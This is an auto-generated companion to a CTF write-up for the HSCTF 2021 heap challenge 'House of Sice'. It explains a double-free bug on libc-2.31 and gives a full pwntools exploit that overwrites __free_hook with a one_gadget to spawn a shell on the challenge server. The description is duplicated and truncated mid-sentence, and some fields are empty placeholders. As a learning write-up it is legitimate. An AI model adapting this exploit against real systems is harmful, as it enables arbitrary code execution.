# House.of.Sice

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-06D6100064B7BA62`
> Repository: nobodyisnobody/write-ups
> Original path: HSCTF.8.CTF.2021/House.of.Sice/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/HSCTF.8.CTF.2021/House.of.Sice/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** HSCTF.8.CTF.2021
**Difficulty:** 

## Description

​House of Sice was a Heap Challenge from HSCTF 8 (2021). It use libc-2.31. executable was compiled with all protections, as you can see Well you have a menu where you can sell of buy Deets.. Basically you can allocate up to 16 blocs of 8 bytes, and choose their content which is a 64bit value. One of the bloc can be allocated with calloc instead of malloc. You can also free the bloc, and here is the vulnerability, there is no check if the bloc has already been freed, and the bloc pointer in the index table , is not zeroed. There is no edit function. So basically it is a double free vulnerability. The attack we will use is a classic one, called , fastbin dup explained here: https://github.com/shellphish/how2heap/blob/master/glibc_2.31/fastbin_dup.c or here: https://hackmd.io/@u1f383/Sy_2pqMAP#fastbin_dup Basically we allocate 10 blocs, free 7 of them to fill a tcache line, then we launch t

## Concept

​House of Sice was a Heap Challenge from HSCTF 8 (2021). It use libc-2.31. executable was compiled with all protections, as you can see Well you have a menu where you can sell of buy Deets.. Basically you can allocate up to 16 blocs of 8 bytes, and choose their content which is a 64bit value. One of the bloc can be allocated with calloc instead of malloc. You can also free the bloc, and here is the vulnerability, there is no check if the bloc has already been freed, and the bloc pointer in the index table , is not zeroed. There is no edit function. So basically it is a double free vulnerability. The attack we will use is a classic one, called , fastbin dup explained here: https://github.com/shellphish/how2heap/blob/master/glibc_2.31/fastbin_dup.c or here: https://hackmd.io/@u1f383/Sy_2pqMAP#fastbin_dup Basically we allocate 10 blocs, free 7 of them to fill a tcache line, then we launch t

## Objective

Reproduce the documented solution for House.of.Sice and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, pwntools, gdb

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
addc(libc.symbols['__free_hook'])

addm(0x51)

addm(onegadgets[1])

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.terminal = ['xfce4-terminal', '--title=GDB-Pwn', '--zoom=0', '--geometry=128x98+1100+0', '-e']
context.log_level = 'info'

# Set up pwntools for the correct architecture
exe = context.binary = ELF('./house_of_sice')
libc = ELF('./libc-2.31.so')

host = args.HOST or 'house-of-sice.hsc.tf'
port = int(args.PORT or 1337)

def local(argv=[], *a, **kw):
    '''Execute the target binary locally'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

def remote(argv=[], *a, **kw):
    '''Connect to the process on the remote host'''
    io = connect(host, port)
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)
    return io

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.LOCAL:
        return local(argv, *a, **kw)
    else:
        return remote(argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
source ~/gdb.plugins/gef/gef.py
continue
'''.format(**locals())

#===========================================================

def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', filename]).decode().split(' ')]

io = start()

io.recvuntil('deet: ', drop=True)
libc.address = int(io.recvuntil('\n', drop=True),16) - libc.symbols['system']
print('libc base = {:#x}'.format(libc.address))

onegadgets = one_gadget('libc.so.6', libc.address)

def addm(val):
  io.sendlineafter('> ', '1')
  io.sendlineafter('> ', '1')
  io.sendlineafter('> ', str(val))

def addc(val):
  io.sendlineafter('> ', '1')
  io.sendlineafter('> ', '2')
  io.sendlineafter('> ', str(val))

def free(idx):
  io.sendlineafter('> ', '2')
  io.sendlineafter('> ', str(idx))

for i in range(7):
 addm(0x41+i)

addm(0x48)
addm(0x49)
addm(0x4a)

for i in range(7): 
 free(i)

free(8)
free(9)
free(8)

addm(0x50)
addm(0x50)

addc(libc.symbols['__free_hook'])
addm(0x51)
addm(onegadgets[1])

pause()
free(0)

io.interactive()
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `HSCTF.8.CTF.2021/House.of.Sice/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/HSCTF.8.CTF.2021/House.of.Sice/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
